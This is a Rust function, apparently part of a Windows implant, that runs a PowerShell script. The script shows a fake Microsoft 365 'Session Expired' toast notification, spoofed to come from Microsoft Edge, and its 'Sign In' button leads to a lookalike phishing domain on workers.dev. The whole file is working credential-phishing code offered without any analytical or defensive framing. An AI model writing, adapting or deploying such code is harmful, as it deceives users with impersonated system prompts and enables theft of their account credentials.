pub fn credential_prompt() -> bool {
    let script = r#"
[Windows.UI.Notifications.ToastNotificationManager, Windows.UI.Notifications, ContentType = WindowsRuntime] | Out-Null
[Windows.Data.Xml.Dom.XmlDocument, Windows.Data.Xml.Dom, ContentType = WindowsRuntime] | Out-Null
$t = @"
<toast activationType="protocol" launch="https://login.microsoftonline.com.verify-auth.workers.dev">
  <visual><binding template="ToastGeneric">
    <text>Session Expired</text>
    <text>Your Microsoft 365 session has expired. Click to sign in again.</text>
  </binding></visual>
  <actions>
    <action activationType="protocol" arguments="https://login.microsoftonline.com.verify-auth.workers.dev" content="Sign In"/>
    <action activationType="system" arguments="dismiss" content="Later"/>
  </actions>
  <audio src="ms-winsoundevent:Notification.Mail"/>
</toast>
"@
$x = New-Object Windows.Data.Xml.Dom.XmlDocument; $x.LoadXml($t)
$n = [Windows.UI.Notifications.ToastNotificationManager]::CreateToastNotifier('Microsoft.MicrosoftEdge.Stable_8wekyb3d8bbwe!App')
$n.Show((New-Object Windows.UI.Notifications.ToastNotification($x)))
"#;
    crate::utils::win32::run_powershell(script)
}
